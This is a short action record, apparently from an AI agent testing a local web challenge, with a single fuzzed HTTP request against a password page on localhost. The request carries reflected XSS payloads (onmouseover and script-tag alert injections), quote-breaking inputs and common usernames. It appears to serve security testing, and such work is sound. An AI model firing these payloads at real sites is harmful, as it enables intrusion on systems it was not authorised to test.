# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"https":"no","max-requests":8,"method":"GET","regexp-match":"Welcome|49|test|flag|error","url":"http://127.0.0.1:32770/password/{{params::row(p)}}","variables":{"p":["test\" onmouseover=alert(1) x=\"","test\"\u003e\u003cimg src=x\u003e","test%22%3E%3Cscript%3Ealert(1)%3C/script%3E","admin","john","root","test'","test\\"]}},"identifier":"test_reflected_xss_password_page"}
```

